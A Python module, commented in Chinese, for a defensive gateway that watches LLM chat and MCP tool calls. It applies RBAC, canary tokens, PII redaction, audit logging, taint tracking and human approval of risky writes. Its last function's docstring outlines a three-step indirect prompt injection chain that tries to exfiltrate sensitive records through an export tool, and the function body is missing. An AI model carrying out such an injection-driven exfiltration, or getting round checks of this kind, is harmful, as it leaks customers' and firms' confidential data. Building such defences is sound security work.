"""
运行时旁路安全监督引擎 —
1. 对话旁路代理：身份注入上游 Dify/RAGFlow -> 引用切片级 RBAC/金丝雀硬熔断 -> PII 校验脱敏 -> 审计落账；
2. Streamable HTTP MCP 工具代理：准入表校验 -> 角色权限矩阵 -> 跨步污点致命三要素硬阻断 ->
   高危写操作“短窗口无感挂起 + 超时转异步工单 + 飞书交互卡片联动” -> 返回值污点追踪；
3. 三步 IPI（间接提示词注入）链式回放器，直观验证跨轮次污点传播与自动隔离。
"""

from __future__ import annotations

import asyncio
import fnmatch
import json
import time
import uuid
from typing import Any

import httpx

from gateplane.config import UPSTREAM_HTTP_TIMEOUT_SECONDS
from gateplane.db import GatePlaneDB
from gateplane.engines.audit_chain import append_audit_event
from gateplane.engines.pii_guard import (
    is_local_or_private_endpoint,
    redact_structure,
    scan_and_redact,
)
from gateplane.engines.retriever import retrieve_top_docs
from gateplane.models import utc_now_iso

# 外部不可信输入源工具（返回结果会为会话打上 UNTRUSTED 污点）
_UNTRUSTED_SOURCE_TOOLS = {
    "med_read_booking_note",
    "mfg_read_supplier_email",
}

# 敏感读取源工具（返回结果或命中 PII 时打上 SENSITIVE 污点）
_SENSITIVE_SOURCE_TOOLS = {
    "med_read_vip_records",
    "mfg_read_cost_baseline",
}

# 外部导出/网络出口型工具（叠加 UNTRUSTED + SENSITIVE 即触发致命三要素熔断）
_EXTERNAL_EXPORT_TOOLS = {
    "med_export_patients",
    "mfg_export_vendor_bank",
}


class ApprovalWaitHub:
    """内存态短窗口审批事件协调器：实现 ASK 工单的秒级无感唤醒或超时优雅降级"""

    def __init__(self) -> None:
        self._waiters: dict[str, asyncio.Event] = {}

    def register(self, ticket_id: str) -> asyncio.Event:
        """为新创建的待审工单注册等待事件"""
        ev = asyncio.Event()
        self._waiters[ticket_id] = ev
        return ev

    def notify(self, ticket_id: str) -> bool:
        """主管完成审批后立即唤醒挂起的请求协程；返回是否存在在线等待者"""
        ev = self._waiters.get(ticket_id)
        if ev is not None:
            ev.set()
            return True
        return False

    def unregister(self, ticket_id: str) -> None:
        """清理已完成或超时的等待事件句柄"""
        self._waiters.pop(ticket_id, None)


def _match_any_pattern(text: str, patterns: list[str]) -> bool:
    """大小写不敏感通配符/子串匹配"""
    lowered = text.lower()
    return any(fnmatch.fnmatchcase(lowered, p.lower()) or p.lower() in lowered for p in patterns if p.strip())


def _build_feishu_card(
    *,
    workspace_name: str,
    ticket_id: str,
    requester_name: str,
    requester_role: str,
    tool_name: str,
    risk_reason: str,
    args_redacted: dict[str, Any],
) -> dict[str, Any]:
    """构造标准飞书交互式消息卡片（Interactive Card）JSON 载荷"""
    return {
        "msg_type": "interactive",
        "card": {
            "config": {"wide_screen_mode": True},
            "header": {
                "template": "orange",
                "title": {"tag": "plain_text", "content": f"【GatePlane 高危动作审批】{ticket_id}"},
            },
            "elements": [
                {
                    "tag": "div",
                    "fields": [
                        {"is_short": True, "text": {"tag": "lark_md", "content": f"**工作空间**\n{workspace_name}"}},
                        {"is_short": True, "text": {"tag": "lark_md", "content": f"**发起员工**\n{requester_name} ({requester_role})"}},
                        {"is_short": True, "text": {"tag": "lark_md", "content": f"**目标工具**\n`{tool_name}`"}},
                        {"is_short": True, "text": {"tag": "lark_md", "content": f"**风控等级**\nASK · 需主管核准"}},
                    ],
                },
                {
                    "tag": "div",
                    "text": {"tag": "lark_md", "content": f"**触发原因**：{risk_reason}\n**脱敏参数**：`{json.dumps(args_redacted, ensure_ascii=False)}`"},
                },
                {
                    "tag": "note",
                    "elements": [{"tag": "plain_text", "content": "请在 GatePlane 审批中心或演练台点击「批准放行 / 驳回阻断」；超期将自动转异步工单。"}],
                },
            ],
        },
    }


async def _try_push_feishu(webhook_url: str, card_payload: dict[str, Any]) -> str:
    """若配置了真实飞书 Webhook 则异步推送卡片，否则返回本地仿真卡片状态"""
    url = webhook_url.strip()
    if not url:
        return "SIMULATED_LOCAL_CARD"
    try:
        use_proxy = not is_local_or_private_endpoint(url)
        async with httpx.AsyncClient(trust_env=use_proxy) as client:
            r = await client.post(url, json=card_payload, timeout=5.0)
            return "DELIVERED_WEBHOOK" if r.status_code < 400 else f"WEBHOOK_HTTP_{r.status_code}"
    except Exception as exc:
        return f"WEBHOOK_FAILED:{str(exc)[:60]}"


async def _call_upstream_mcp(
    mcp_http_url: str,
    *,
    workspace_id: str,
    tool_name: str,
    arguments: dict[str, Any],
) -> dict[str, Any]:
    """按 Streamable HTTP JSON-RPC 2.0 协议转发工具调用至下游真实/仿真 MCP 服务"""
    rpc_payload = {
        "jsonrpc": "2.0",
        "id": f"gp-{uuid.uuid4().hex[:8]}",
        "method": "tools/call",
        "params": {
            "name": tool_name,
            "arguments": {**arguments, "_workspace_id": workspace_id},
        },
    }
    use_proxy = not is_local_or_private_endpoint(mcp_http_url)
    async with httpx.AsyncClient(trust_env=use_proxy) as client:
        resp = await client.post(mcp_http_url, json=rpc_payload, timeout=UPSTREAM_HTTP_TIMEOUT_SECONDS)
        resp.raise_for_status()
        data = resp.json()
        return data.get("result", data)


async def guard_chat_exchange(
    db: GatePlaneDB,
    *,
    workspace_id: str,
    user_id: str,
    query: str,
    session_id: str,
    provider: str = "dify",
) -> dict[str, Any]:
    """
    对话旁路安全网关：透传至上游 Dify 或 RAGFlow -> 执行切片 RBAC/金丝雀硬熔断 ->
    对回答与引用执行 PII 掩码脱敏 -> 写入审计哈希链并返回 X-Ray 透视详情。
    """
    t0 = time.perf_counter()
    ws = db.get_workspace(workspace_id)
    ident = db.get_identity(workspace_id, user_id)
    if not ws or not ident:
        raise ValueError("工作空间或员工身份不存在")

    now = utc_now_iso()
    db.bump_session_turn(workspace_id, session_id, now)

    upstream_mode = str(ws.get("upstream_mode") or "sim")
    if upstream_mode == "real_llm":
        # 直连真实大模型 RAG 模式：先基于本地 ACTIVE 知识库做确定性检索，再调 OpenAI 兼容模型生成回答
        active_docs = db.list_documents(workspace_id, status="ACTIVE")
        raw_cits, _lines = retrieve_top_docs(active_docs, query)
        citations = [
            {
                "doc_id": str(c.get("document_id") or ""),
                "doc_name": str(c.get("document_name") or ""),
                "content": str(c.get("content") or ""),
                "score": c.get("score"),
            }
            for c in raw_cits
        ]
        llm_base = str(ws.get("llm_base_url") or "").rstrip("/")
        llm_key = str(ws.get("llm_api_key") or "").strip()
        llm_model = str(ws.get("llm_model") or "deepseek-chat")
        upstream_url = f"{llm_base}/chat/completions"
        if not llm_base or not llm_key:
            raise ValueError("当前处于直连真实大模型模式 (real_llm)，请先在配置页填写 LLM Base URL 与 API Key。")

        ctx_block = "\n\n".join(
            f"[{c['doc_id']}《{c['doc_name']}》]\n{c['content']}" for c in citations
        ) or "（当前未检索到相关知识库切片）"
        prompt = (
            "你是企业知识库问答助手。请严格依据以下【检索参考资料】回答员工提问；"
            "若资料未收录，请直接回复“知识库未收录相关业务规定，无法回答”；"
            "若同时出现新旧版本冲突条款，请明确指出两处冲突点。\n\n"
            f"【检索参考资料】\n{ctx_block}\n\n【员工提问】{query}"
        )
        req_headers = {"Content-Type": "application/json", "Authorization": f"Bearer {llm_key}"}
        use_proxy = not is_local_or_private_endpoint(upstream_url)
        async with httpx.AsyncClient(trust_env=use_proxy) as client:
            resp = await client.post(
                upstream_url,
                headers=req_headers,
                json={"model": llm_model, "messages": [{"role": "user", "content": prompt}], "temperature": 0.2},
                timeout=30.0,
            )
            upstream_ms = int((time.perf_counter() - t0) * 1000)
            resp.raise_for_status()
            llm_data = resp.json()
        raw_answer = str(((llm_data.get("choices") or [{}])[0].get("message") or {}).get("content") or "")
    else:
        req_headers = {"Content-Type": "application/json"}
        if provider == "ragflow":
            chat_id = str(ws.get("ragflow_chat_id") or "").strip() or workspace_id
            upstream_url = f"{ws['ragflow_base_url'].rstrip('/')}/api/v1/chats/{chat_id}/completions"
            rf_key = str(ws.get("ragflow_api_key") or "").strip()
            if rf_key:
                req_headers["Authorization"] = f"Bearer {rf_key}"
            req_body: dict[str, Any] = {"question": query, "stream": False, "user": user_id, "role": ident["role"]}
        else:
            upstream_url = f"{ws['dify_base_url'].rstrip('/')}/v1/chat-messages"
            dify_key = str(ws.get("dify_api_key") or "").strip()
            if dify_key:
                req_headers["Authorization"] = f"Bearer {dify_key}"
            req_body = {
                "query": query,
                "response_mode": "blocking",
                "user": user_id,
                "inputs": {"workspace_id": workspace_id, "role": ident["role"]},
            }

        use_proxy = not is_local_or_private_endpoint(upstream_url)
        async with httpx.AsyncClient(trust_env=use_proxy) as client:
            resp = await client.post(upstream_url, headers=req_headers, json=req_body, timeout=UPSTREAM_HTTP_TIMEOUT_SECONDS)
            upstream_ms = int((time.perf_counter() - t0) * 1000)
            resp.raise_for_status()
            data = resp.json()

        if provider == "ragflow":
            rd = data.get("data") or {}
            raw_answer = str(rd.get("answer") or "")
            raw_chunks = ((rd.get("reference") or {}).get("chunks")) or []
            citations = [
                {
                    "doc_id": str(c.get("document_id") or c.get("doc_id") or ""),
                    "doc_name": str(c.get("document_name") or c.get("doc_name") or ""),
                    "content": str(c.get("content") or ""),
                    "score": c.get("similarity", c.get("score")),
                }
                for c in raw_chunks
                if isinstance(c, dict)
            ]
        else:
            raw_answer = str(data.get("answer") or "")
            raw_chunks = ((data.get("metadata") or {}).get("retriever_resources")) or []
            citations = [
                {
                    "doc_id": str(c.get("document_id") or ""),
                    "doc_name": str(c.get("document_name") or ""),
                    "content": str(c.get("content") or ""),
                    "score": c.get("score"),
                }
                for c in raw_chunks
                if isinstance(c, dict)
            ]

    # 1. RBAC 越权切片与金丝雀硬熔断检查
    forbid_patterns = ident["forbidden_doc_patterns"]
    canaries = ident["canary_tokens"]
    rbac_hits: list[str] = []
    for cit in citations:
        if forbid_patterns and (_match_any_pattern(cit["doc_id"], forbid_patterns) or _match_any_pattern(cit["doc_name"], forbid_patterns)):
            rbac_hits.append(f"禁区文档 {cit['doc_id']}")
        for tok in canaries:
            if tok and tok in cit["content"]:
                rbac_hits.append("机密金丝雀标识")
    for tok in canaries:
        if tok and tok in raw_answer:
            rbac_hits.append("回答含机密金丝雀标识")

    if rbac_hits:
        verdict = "DENY"
        # 严禁在返回给低权限用户的熔断文案中回显原始金丝雀令牌值
        blocked_answer = (
            f"【GatePlane RBAC 安全熔断】员工「{ident['display_name']}（{ident['title']}）」"
            f"无权访问目标受限资源（触发策略：{', '.join(dict.fromkeys(rbac_hits))}），已整条拦截并留存审计记录。"
        )
        final_citations: list[dict[str, Any]] = []
        pii_findings_list: list[dict[str, Any]] = []
        raw_preview_redacted = f"[已拦截 {len(citations)} 条高敏引用切片，零明文输出]"
        summary = f"对话 RBAC 熔断拦截：{ident['display_name']}({ident['role']}) 尝试检索受限资料。"
        db.add_session_taints(workspace_id, session_id, ["SENSITIVE"], now)
    else:
        # 2. PII 扫描与按角色脱敏（保持业务可用性同时严防身份证/银行卡/手机号裸奔）
        verdict = "ALLOW"
        ans_scan = scan_and_redact(raw_answer, mask_mode=ident["pii_mask_mode"], canary_tokens=canaries)
        final_answer = ans_scan.redacted_text
        # 回答与引用切片可能包含同一敏感值，按 (rule_id, masked_value) 去重以保持 X-Ray 透视简洁
        seen_pii: set[tuple[str, str]] = set()
        pii_findings_list = []
        for f in ans_scan.findings:
            key = (f.rule_id, f.masked_value)
            if key not in seen_pii:
                seen_pii.add(key)
                pii_findings_list.append(
                    {"rule_id": f.rule_id, "label": f.label, "masked_value": f.masked_value, "secret_hash": f.secret_hash}
                )
        final_citations = []
        for cit in citations:
            cs = scan_and_redact(cit["content"], mask_mode=ident["pii_mask_mode"], canary_tokens=canaries)
            final_citations.append({**cit, "content": cs.redacted_text})
            for f in cs.findings:
                key = (f.rule_id, f.masked_value)
                if key not in seen_pii:
                    seen_pii.add(key)
                    pii_findings_list.append(
                        {"rule_id": f.rule_id, "label": f.label, "masked_value": f.masked_value, "secret_hash": f.secret_hash}
                    )
        blocked_answer = final_answer
        # 若检测到 PII，记录会话 SENSITIVE 污点与单向哈希指纹
        if ans_scan.has_pii or pii_findings_list:
            db.add_session_taints(workspace_id, session_id, ["SENSITIVE"], now)
            db.upsert_taint_node(
                workspace_id,
                session_id,
                f"chat::{provider}",
                "knowledge",
                f"{provider.upper()} 知识库检索",
                ["SENSITIVE"],
                secret_hashes=list({f["secret_hash"] for f in pii_findings_list}),
            )
            db.upsert_taint_node(workspace_id, session_id, f"session::{session_id}", "session", f"会话 {session_id[-6:]}", ["SENSITIVE"])
            db.add_taint_edge(
                workspace_id, session_id, 1, f"chat::{provider}", f"session::{session_id}",
                "RAG_READ", f"{provider}_chat", "ALLOW", "检索返回含已脱敏 PII，标记敏感污点", now,
            )
        raw_preview_redacted = (
            f"命中 {len(pii_findings_list)} 项敏感字段并已完成掩码脱敏"
            if pii_findings_list
            else "未检出敏感 PII 字段"
        )
        summary = f"对话放行：{ident['display_name']}({ident['role']}) 提问，召回 {len(final_citations)} 条切片，脱敏 {len(pii_findings_list)} 处 PII。"

    total_ms = int((time.perf_counter() - t0) * 1000)
    audit = append_audit_event(
        db,
        workspace_id=workspace_id,
        actor_id=ident["user_id"],
        actor_name=ident["display_name"],
        actor_role=ident["role"],
        event_type="CHAT_RBAC_BLOCKED" if verdict == "DENY" else ("CHAT_PII_REDACTED" if pii_findings_list else "CHAT_ALLOWED"),
        verdict=verdict,
        target_resource=citations[0]["doc_id"] if citations else f"{provider}:knowledge",
        summary=summary,
        detail={
            "question": query[:200],
            "provider": provider,
            "rbac_hits": rbac_hits,
            "pii_count": len(pii_findings_list),
            "citations_count": len(citations),
        },
    )

    return {
        "verdict": verdict,
        "answer": blocked_answer,
        "citations": final_citations,
        "provider": provider,
        "session_id": session_id,
        "xray": {
            "upstream_url": upstream_url,
            "upstream_latency_ms": upstream_ms,
            "gateway_overhead_ms": max(1, total_ms - upstream_ms),
            "total_latency_ms": total_ms,
            "actor": {
                "user_id": ident["user_id"],
                "display_name": ident["display_name"],
                "title": ident["title"],
                "role": ident["role"],
                "pii_mask_mode": ident["pii_mask_mode"],
            },
            "rbac_hits": list(dict.fromkeys(rbac_hits)),
            "pii_findings": pii_findings_list,
            "redaction_summary": raw_preview_redacted,
            "audit_seq_id": audit["seq_id"],
            "audit_hash": audit["entry_hash"][:16],
        },
        "taint_snapshot": db.get_taint_snapshot(workspace_id, session_id),
    }


async def guard_mcp_call(
    db: GatePlaneDB,
    wait_hub: ApprovalWaitHub,
    *,
    workspace_id: str,
    user_id: str,
    session_id: str,
    tool_name: str,
    arguments: dict[str, Any],
    wait_seconds: float | None = None,
    notify_feishu: bool = True,
) -> dict[str, Any]:
    """
    Streamable HTTP MCP 神经符号运行时监督入口：
    Tier 1 毫秒级拦截未准入/越权/致命三要素 -> ASK 短窗口无感挂起联动飞书卡片 -> PostTool 污点更新。
    """
    t0 = time.perf_counter()
    ws = db.get_workspace(workspace_id)
    ident = db.get_identity(workspace_id, user_id)
    if not ws or not ident:
        raise ValueError("工作空间或员工身份不存在")

    now = utc_now_iso()
    turn_id = db.bump_session_turn(workspace_id, session_id, now)
    sess = db.ensure_session(workspace_id, session_id, now)
    sess_key = f"session::{session_id}"
    tool_key = f"mcp::{tool_name}"
    db.upsert_taint_node(workspace_id, session_id, sess_key, "session", f"会话 {session_id[-6:]}", sess["taint_tags"])

    args_redacted, arg_findings, arg_hashes = redact_structure(
        arguments, mask_mode="strict", canary_tokens=ident["canary_tokens"]
    )

    def _deny(code: str, reason: str, *, quarantine: bool = False) -> dict[str, Any]:
        if quarantine:
            db.add_session_taints(workspace_id, session_id, sess["taint_tags"], now, quarantine_reason=reason)
        db.upsert_taint_node(workspace_id, session_id, tool_key, "sink" if tool_name in _EXTERNAL_EXPORT_TOOLS else "tool", tool_name, ["BLOCKED"])
        db.add_taint_edge(workspace_id, session_id, turn_id, sess_key, tool_key, "EXFIL_BLOCKED" if code == "LETHAL_TRIFECTA" else "CALL_DENIED", tool_name, "DENY", reason, now)
        audit = append_audit_event(
            db,
            workspace_id=workspace_id,
            actor_id=ident["user_id"],
            actor_name=ident["display_name"],
            actor_role=ident["role"],
            event_type=f"MCP_{code}",
            verdict="DENY",
            target_resource=tool_name,
            summary=f"工具调用硬阻断 ({code})：{ident['display_name']} -> {tool_name}。",
            detail={"reason": reason, "arguments_redacted": args_redacted, "taint_tags": sess["taint_tags"]},
        )
        return {
            "verdict": "DENY",
            "code": code,
            "tool_name": tool_name,
            "reason": reason,
            "session_id": session_id,
            "result": None,
            "ticket": None,
            "latency_ms": int((time.perf_counter() - t0) * 1000),
            "audit_seq_id": audit["seq_id"],
            "taint_snapshot": db.get_taint_snapshot(workspace_id, session_id),
        }

    # 1. 校验外部工具上架准入表状态（防提示词投毒工具潜入）
    reg_row = db.fetch_one(
        "SELECT * FROM tool_registry WHERE workspace_id = ? AND tool_name = ?",
        (workspace_id, tool_name),
    )
    if reg_row and reg_row["status"] == "QUARANTINED":
        return _deny("TOOL_QUARANTINED", f"工具 {tool_name} 未通过上架安全扫描（风险分 {reg_row['risk_score']}），已被平台隔离禁止调用。", quarantine=False)

    # 2. 跨步污点与致命三要素检查（UNTRUSTED + SENSITIVE -> EXTERNAL_EXPORT）
    has_untrusted = "UNTRUSTED" in sess["taint_tags"]
    has_sensitive = "SENSITIVE" in sess["taint_tags"] or bool(arg_findings)
    if tool_name in _EXTERNAL_EXPORT_TOOLS and has_untrusted and has_sensitive:
        return _deny(
            "LETHAL_TRIFECTA",
            "触发「致命三要素」跨步污点熔断：当前会话已接触不可信外部内容（UNTRUSTED）且读取过敏感档案/PII（SENSITIVE），严禁再向外部导出出口发送数据！会话已自动隔离。",
            quarantine=True,
        )

    # 3. 角色权限矩阵检查
    if tool_name in ident["denied_tools"]:
        return _deny("ROLE_DENIED", f"员工「{ident['display_name']}（{ident['title']}）」无权调用高危工具 {tool_name}。")

    # 4. 高危写操作：ASK 短窗口无感挂起 + 飞书交互卡片 + 超时转异步工单
    if tool_name in ident["ask_tools"]:
        effective_wait = float(ws["ask_wait_seconds"]) if wait_seconds is None else float(wait_seconds)
        ticket_id = f"TK-{uuid.uuid4().hex[:8].upper()}"
        risk_reason = f"员工「{ident['display_name']}」请求执行高危业务写操作 {tool_name}，按企业风控基线需主管或飞书卡片核准。"
        card = _build_feishu_card(
            workspace_name=ws["name"],
            ticket_id=ticket_id,
            requester_name=ident["display_name"],
            requester_role=ident["title"],
            tool_name=tool_name,
            risk_reason=risk_reason,
            args_redacted=args_redacted,
        )
        delivery_status = await _try_push_feishu(ws["feishu_webhook_url"], card) if notify_feishu else "SKIPPED"
        db.execute(
            """
            INSERT INTO approval_tickets (
                ticket_id, workspace_id, session_id, requester_id, requester_name, requester_role,
                tool_name, arguments_redacted_json, arguments_raw_json, risk_reason, taint_tags_json,
                status, feishu_card_json, feishu_delivery_status, created_at
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 'PENDING', ?, ?, ?)
            """,
            (
                ticket_id,
                workspace_id,
                session_id,
                ident["user_id"],
                ident["display_name"],
                ident["role"],
                tool_name,
                json.dumps(args_redacted, ensure_ascii=False),
                json.dumps(arguments, ensure_ascii=False),
                risk_reason,
                json.dumps(sess["taint_tags"], ensure_ascii=False),
                json.dumps(card, ensure_ascii=False),
                delivery_status,
                now,
            ),
        )
        db.upsert_taint_node(workspace_id, session_id, tool_key, "tool", tool_name, ["ASK_HITL"])
        db.add_taint_edge(workspace_id, session_id, turn_id, sess_key, tool_key, "WAIT_APPROVAL", tool_name, "ASK", f"等待审批 {ticket_id}", now)
        append_audit_event(
            db,
            workspace_id=workspace_id,
            actor_id=ident["user_id"],
            actor_name=ident["display_name"],
            actor_role=ident["role"],
            event_type="MCP_ASK_CREATED",
            verdict="ASK",
            target_resource=f"{tool_name}:{ticket_id}",
            summary=f"触发人工审批工单 {ticket_id}：{ident['display_name']} -> {tool_name}（飞书状态：{delivery_status}）。",
            detail={"ticket_id": ticket_id, "arguments_redacted": args_redacted},
        )

        # 注册短窗口事件等待主管实时批复
        if effective_wait > 0:
            ev = wait_hub.register(ticket_id)
            try:
                await asyncio.wait_for(ev.wait(), timeout=effective_wait)
            except asyncio.TimeoutError:
                pass
            finally:
                wait_hub.unregister(ticket_id)

        ticket_row = db.fetch_one("SELECT * FROM approval_tickets WHERE ticket_id = ?", (ticket_id,))
        assert ticket_row is not None
        if ticket_row["status"] == "APPROVED":
            # 窗口期内获批：立即当场转发下游执行并清理原始参数缓存，实现无缝回传
            upstream_result = await _call_upstream_mcp(
                ws["mcp_http_url"], workspace_id=workspace_id, tool_name=tool_name, arguments=arguments
            )
            db.execute(
                "UPDATE approval_tickets SET downstream_result_json = ?, resumed = 1, arguments_raw_json = '{}' WHERE ticket_id = ?",
                (json.dumps(upstream_result, ensure_ascii=False), ticket_id),
            )
            db.add_taint_edge(workspace_id, session_id, turn_id, sess_key, tool_key, "APPROVED_CALL", tool_name, "ALLOW", f"主管 {ticket_row['approver_name']} 实时批准放行", utc_now_iso())
            audit = append_audit_event(
                db,
                workspace_id=workspace_id,
                actor_id=ident["user_id"],
                actor_name=ident["display_name"],
                actor_role=ident["role"],
                event_type="MCP_ASK_APPROVED_EXEC",
                verdict="ALLOW",
                target_resource=f"{tool_name}:{ticket_id}",
                summary=f"工单 {ticket_id} 窗口期内获批（{ticket_row['approver_name']}），网关已实时放行下游执行。",
                detail={"ticket_id": ticket_id},
            )
            return {
                "verdict": "ALLOW",
                "code": "APPROVED_LIVE",
                "tool_name": tool_name,
                "reason": f"已由「{ticket_row['approver_name']}」实时批准放行，网关完成下游执行。",
                "session_id": session_id,
                "result": upstream_result,
                "ticket": _hydrate_ticket(db.fetch_one("SELECT * FROM approval_tickets WHERE ticket_id = ?", (ticket_id,))),
                "latency_ms": int((time.perf_counter() - t0) * 1000),
                "audit_seq_id": audit["seq_id"],
                "taint_snapshot": db.get_taint_snapshot(workspace_id, session_id),
            }

        if ticket_row["status"] == "REJECTED":
            return _deny("REJECTED_BY_APPROVER", f"审批工单 {ticket_id} 已被「{ticket_row['approver_name']}」驳回：{ticket_row.get('approver_note') or '风险不予放行'}")

        # 超时仍未批复：优雅降级为异步工单，绝不报错拖死线程
        return {
            "verdict": "ASK",
            "code": "ASK_PENDING_ASYNC",
            "tool_name": tool_name,
            "reason": f"审批等待窗口（{effective_wait:.0f}s）已满，已自动转为异步工单 {ticket_id}；批准后可凭工单号幂等续跑。",
            "session_id": session_id,
            "result": None,
            "ticket": _hydrate_ticket(ticket_row),
            "latency_ms": int((time.perf_counter() - t0) * 1000),
            "taint_snapshot": db.get_taint_snapshot(workspace_id, session_id),
        }

    # 5. 普通允许工具：转发真实/仿真 MCP 上游执行
    upstream_result = await _call_upstream_mcp(
        ws["mcp_http_url"], workspace_id=workspace_id, tool_name=tool_name, arguments=arguments
    )
    redacted_result, res_findings, res_hashes = redact_structure(
        upstream_result, mask_mode=ident["pii_mask_mode"], canary_tokens=ident["canary_tokens"]
    )

    # 6. PostToolUse 确定性污点更新（仅存单向 SHA-256 指纹，绝不落盘明文密钥/身份证）
    new_tags: list[str] = []
    if tool_name in _UNTRUSTED_SOURCE_TOOLS:
        new_tags.append("UNTRUSTED")
        db.upsert_taint_node(workspace_id, session_id, tool_key, "untrusted", f"不可信源: {tool_name}", ["UNTRUSTED"])
        db.add_taint_edge(workspace_id, session_id, turn_id, tool_key, sess_key, "STDOUT_TO_SESSION", tool_name, "ALLOW", "外部文本回流至会话上下文，标记 UNTRUSTED", now)
    elif tool_name in _SENSITIVE_SOURCE_TOOLS or res_findings:
        new_tags.append("SENSITIVE")
        db.upsert_taint_node(workspace_id, session_id, tool_key, "sensitive", f"敏感源: {tool_name}", ["SENSITIVE"], secret_hashes=res_hashes or arg_hashes)
        db.add_taint_edge(workspace_id, session_id, turn_id, tool_key, sess_key, "READS_SENSITIVE", tool_name, "ALLOW", "读取高敏记录/PII，仅留存 SHA-256 指纹", now)
    else:
        db.upsert_taint_node(workspace_id, session_id, tool_key, "tool", tool_name, ["TRUSTED"])
        db.add_taint_edge(workspace_id, session_id, turn_id, sess_key, tool_key, "CALL_READONLY", tool_name, "ALLOW", "只读合规调用", now)

    if new_tags:
        db.add_session_taints(workspace_id, session_id, new_tags, now)

    audit = append_audit_event(
        db,
        workspace_id=workspace_id,
        actor_id=ident["user_id"],
        actor_name=ident["display_name"],
        actor_role=ident["role"],
        event_type="MCP_TOOL_ALLOWED",
        verdict="ALLOW",
        target_resource=tool_name,
        summary=f"工具放行执行：{ident['display_name']} -> {tool_name}（新增污点: {','.join(new_tags) or '无'}）。",
        detail={"new_taints": new_tags, "pii_redacted_count": len(res_findings)},
    )

    return {
        "verdict": "ALLOW",
        "code": "ALLOWED",
        "tool_name": tool_name,
        "reason": "通过工具准入表、角色权限及跨步污点校验。",
        "session_id": session_id,
        "result": redacted_result,
        "ticket": None,
        "latency_ms": int((time.perf_counter() - t0) * 1000),
        "audit_seq_id": audit["seq_id"],
        "taint_snapshot": db.get_taint_snapshot(workspace_id, session_id),
    }


def _hydrate_ticket(row: dict[str, Any] | None) -> dict[str, Any] | None:
    """将数据库工单行解析为前端友好的 JSON 结构"""
    if not row:
        return None
    return {
        "ticket_id": row["ticket_id"],
        "workspace_id": row["workspace_id"],
        "session_id": row["session_id"],
        "requester_id": row["requester_id"],
        "requester_name": row["requester_name"],
        "requester_role": row["requester_role"],
        "tool_name": row["tool_name"],
        "arguments_redacted": json.loads(row["arguments_redacted_json"] or "{}"),
        "risk_reason": row["risk_reason"],
        "taint_tags": json.loads(row["taint_tags_json"] or "[]"),
        "status": row["status"],
        "feishu_card": json.loads(row["feishu_card_json"] or "{}"),
        "feishu_delivery_status": row["feishu_delivery_status"],
        "approver_name": row["approver_name"],
        "approver_note": row["approver_note"],
        "downstream_result": json.loads(row["downstream_result_json"]) if row.get("downstream_result_json") else None,
        "resumed": bool(row["resumed"]),
        "created_at": row["created_at"],
        "decided_at": row["decided_at"],
    }


def list_tickets(db: GatePlaneDB, workspace_id: str) -> list[dict[str, Any]]:
    """查询指定工作空间的审批工单（按创建时间倒序）"""
    rows = db.fetch_all(
        "SELECT * FROM approval_tickets WHERE workspace_id = ? ORDER BY created_at DESC",
        (workspace_id,),
    )
    return [t for r in rows if (t := _hydrate_ticket(r)) is not None]


def decide_ticket(
    db: GatePlaneDB,
    wait_hub: ApprovalWaitHub,
    workspace_id: str,
    ticket_id: str,
    *,
    decision: str,
    approver_name: str,
    note: str,
) -> dict[str, Any]:
    """处理主管审批决定并尝试即时唤醒短窗口等待协程"""
    row = db.fetch_one(
        "SELECT * FROM approval_tickets WHERE ticket_id = ? AND workspace_id = ?",
        (ticket_id, workspace_id),
    )
    if not row:
        raise ValueError(f"审批工单不存在: {ticket_id}")
    if row["status"] != "PENDING":
        return {"ticket": _hydrate_ticket(row), "live_waiter_woken": False}

    new_status = "APPROVED" if decision == "APPROVE" else "REJECTED"
    now = utc_now_iso()
    db.execute(
        """
        UPDATE approval_tickets
        SET status = ?, approver_name = ?, approver_note = ?, decided_at = ?
        WHERE ticket_id = ?
        """,
        (new_status, approver_name, note, now, ticket_id),
    )
    if new_status == "REJECTED":
        db.execute("UPDATE approval_tickets SET arguments_raw_json = '{}' WHERE ticket_id = ?", (ticket_id,))

    woken = wait_hub.notify(ticket_id)
    append_audit_event(
        db,
        workspace_id=workspace_id,
        actor_id="approver",
        actor_name=approver_name,
        actor_role="director",
        event_type=f"APPROVAL_{new_status}",
        verdict="ALLOW" if new_status == "APPROVED" else "DENY",
        target_resource=f"{row['tool_name']}:{ticket_id}",
        summary=f"主管「{approver_name}」将工单 {ticket_id} 裁决为 {new_status}（实时唤醒={woken}）。",
        detail={"note": note, "tool_name": row["tool_name"]},
    )
    updated = db.fetch_one("SELECT * FROM approval_tickets WHERE ticket_id = ?", (ticket_id,))
    return {"ticket": _hydrate_ticket(updated), "live_waiter_woken": woken}


async def resume_ticket(
    db: GatePlaneDB,
    workspace_id: str,
    ticket_id: str,
) -> dict[str, Any]:
    """凭已批准工单号幂等续跑下游 MCP 调用（若已执行则直接返回缓存结果，严防重复扣款）"""
    ws = db.get_workspace(workspace_id)
    row = db.fetch_one(
        "SELECT * FROM approval_tickets WHERE ticket_id = ? AND workspace_id = ?",
        (ticket_id, workspace_id),
    )
    if not ws or not row:
        raise ValueError("工作空间或工单不存在")
    if row["status"] != "APPROVED":
        raise PermissionError(f"工单 {ticket_id} 当前状态为 {row['status']}，不可续跑")
    if row["resumed"] and row["downstream_result_json"]:
        return {
            "idempotent_hit": True,
            "ticket": _hydrate_ticket(row),
            "result": json.loads(row["downstream_result_json"]),
        }

    raw_args = json.loads(row["arguments_raw_json"] or "{}")
    upstream_result = await _call_upstream_mcp(
        ws["mcp_http_url"],
        workspace_id=workspace_id,
        tool_name=row["tool_name"],
        arguments=raw_args,
    )
    db.execute(
        "UPDATE approval_tickets SET downstream_result_json = ?, resumed = 1, arguments_raw_json = '{}' WHERE ticket_id = ?",
        (json.dumps(upstream_result, ensure_ascii=False), ticket_id),
    )
    updated = db.fetch_one("SELECT * FROM approval_tickets WHERE ticket_id = ?", (ticket_id,))
    return {
        "idempotent_hit": False,
        "ticket": _hydrate_ticket(updated),
        "result": upstream_result,
    }


async def replay_ipi_chain(
    db: GatePlaneDB,
    wait_hub: ApprovalWaitHub,
    *,
    workspace_id: str,
    user_id: str,
    session_id: str,
) -> dict[str, Any]:
    """
    真实执行三步间接提示词注入（IPI）跨轮次攻击链：
    Step 1 读取含隐藏注入的外部备注/邮件 (UNTRUSTED) ->
    Step 2 读取高敏档案/底价记录 (SENSITIVE + SHA-256 指纹) ->
    Step 3 试图调用外部导出工具 (触发 LETHAL_TRIFECTA 硬熔断 + 自动隔离会话)。
    """
